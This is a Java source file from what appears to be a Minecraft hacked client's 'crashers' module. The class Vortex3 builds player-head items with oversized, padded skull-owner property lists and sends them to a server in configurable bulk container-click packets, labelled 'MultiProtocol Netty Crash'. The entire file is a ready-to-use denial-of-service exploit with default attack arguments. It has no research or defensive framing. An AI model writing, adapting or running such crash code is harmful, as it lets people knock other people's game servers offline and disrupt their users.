package us.whitedev.crashers.impl;

import de.florianmichael.vialoadingbase.ViaLoadingBase;
import it.unimi.dsi.fastutil.ints.Int2ObjectArrayMap;
import it.unimi.dsi.fastutil.ints.Int2ObjectOpenHashMap;
import java.util.ArrayList;
import java.util.List;
import java.util.Locale;
import java.util.Optional;
import java.util.UUID;
import java.util.concurrent.ThreadLocalRandom;
import java.util.stream.IntStream;
import net.minecraft.nbt.CompoundTag;
import net.minecraft.nbt.ListTag;
import net.minecraft.network.protocol.game.ServerboundContainerClickPacket;
import net.minecraft.world.inventory.ClickType;
import net.minecraft.world.item.Items;
import us.whitedev.crashers.Crasher;
import us.whitedev.gui.clickgui.ClickGui;
import us.whitedev.helpers.BypassHelper;
import us.whitedev.helpers.PacketHelper;
import us.whitedev.protocol.XynisProtocol;
import us.whitedev.protocol.components.data.DataComponents;
import us.whitedev.protocol.components.data.impl.DataProfile;
import us.whitedev.protocol.components.objects.ItemStack;
import us.whitedev.protocol.packets.PacketCodec;
import us.whitedev.protocol.packets.play.PacketContainerClick;
import us.whitedev.utils.OptionType;
import us.whitedev.utils.OptionUtil;

public class Vortex3
implements Crasher {
    private static final String METHOD_NAME = "Vortex3";
    private boolean enabled = false;

    @Override
    public void onMethod(String[] args) {
        int packets = Integer.parseInt(args[2]);
        int size = Integer.parseInt(args[3]);
        int length = Integer.parseInt(args[4]);
        String type = args[5].toLowerCase(Locale.ROOT);
        this.setEnabled(true);
        msgHelper.sendMessage("Starting crashing with &f" + (ClickGui.IS_VISIBLE ? this.getName() : "******"), true);
        int protocol = ViaLoadingBase.getInstance().getTargetVersion().getVersion();
        if (XynisProtocol.SUPPORTED_PROTOCOLS.contains(protocol)) {
            ItemStack itemStack = this.getDataSkullStack(size, length, type);
            PacketCodec.sendPacket(new PacketContainerClick(protocol, 0, 1, 10, PacketContainerClick.ContainerActionType.CLICK_ITEM, PacketContainerClick.ContainerAction.RIGHT_CLICK, itemStack, new Int2ObjectArrayMap<ItemStack>()), packets);
        } else {
            net.minecraft.world.item.ItemStack itemStack = this.getSkullStack(size, length, type);
            for (int i = 0; i < packets; ++i) {
                PacketHelper.send(new ServerboundContainerClickPacket(0, 0, 20, 0, ClickType.PICKUP_ALL, itemStack, new Int2ObjectOpenHashMap<net.minecraft.world.item.ItemStack>()));
            }
        }
        this.setEnabled(false);
        msgHelper.sendMessage("Attack &asuccessful &7finished!", true);
    }

    private net.minecraft.world.item.ItemStack getSkullStack(int size, int length, String propType) {
        CompoundTag skullTag = new CompoundTag();
        CompoundTag skullOwner = new CompoundTag();
        CompoundTag properties = this.getSkullCompound(size, length, propType);
        skullOwner.put("Properties", properties);
        skullOwner.putString("Name", String.valueOf(ThreadLocalRandom.current().nextInt()));
        skullOwner.putString("Id", UUID.randomUUID().toString());
        skullTag.put("SkullOwner", skullOwner);
        return new net.minecraft.world.item.ItemStack(Items.PLAYER_HEAD, 1, Optional.of(skullTag));
    }

    private CompoundTag getSkullCompound(int size, int length, String propType) {
        CompoundTag properties = new CompoundTag();
        switch (propType) {
            case "full": {
                String boostString = bypassHelper.generateString(length, BypassHelper.StringType.BOOST2);
                ListTag propertyList = new ListTag();
                for (int a = 0; a < size; ++a) {
                    CompoundTag compound = new CompoundTag();
                    compound.putString("Value", boostString);
                    compound.putString("Signature", boostString);
                    propertyList.add(compound);
                }
                properties.put("0", propertyList);
                break;
            }
            case "empty": {
                ListTag propertyList = new ListTag();
                IntStream.range(0, size).forEach(i -> propertyList.add(new CompoundTag()));
                properties.put("", propertyList);
            }
        }
        return properties;
    }

    private ItemStack getDataSkullStack(int size, int length, String propType) {
        ArrayList<DataProfile.Property> properties = new ArrayList<DataProfile.Property>();
        switch (propType) {
            case "full": {
                String boostString = bypassHelper.generateString(length, BypassHelper.StringType.BOOST2);
                for (int a = 0; a < size; ++a) {
                    properties.add(new DataProfile.Property("", boostString, boostString));
                }
                break;
            }
            case "empty": {
                IntStream.range(0, size).forEach(i -> properties.add(new DataProfile.Property("", "", "")));
            }
        }
        DataProfile profile = new DataProfile(String.valueOf(ThreadLocalRandom.current().nextInt()), UUID.randomUUID(), properties);
        DataComponents components = new DataComponents();
        components.put(profile);
        return new ItemStack(1, 1, components);
    }

    @Override
    public String getName() {
        return METHOD_NAME;
    }

    @Override
    public boolean getEnabled() {
        return this.enabled;
    }

    @Override
    public void setEnabled(boolean bool) {
        this.enabled = bool;
    }

    @Override
    public List<OptionUtil> getOptions() {
        return List.of(new OptionUtil("Packets", OptionType.INTEGER), new OptionUtil("Size", OptionType.INTEGER), new OptionUtil("Length", OptionType.INTEGER), new OptionUtil("Type", OptionType.LIST, new String[]{"Empty", "Full"}));
    }

    @Override
    public String getArgsUsage() {
        return "packets[100], size[843], length[10], type[empty]";
    }

    @Override
    public String getDescription() {
        return "MultiProtocol Netty Crash";
    }
}
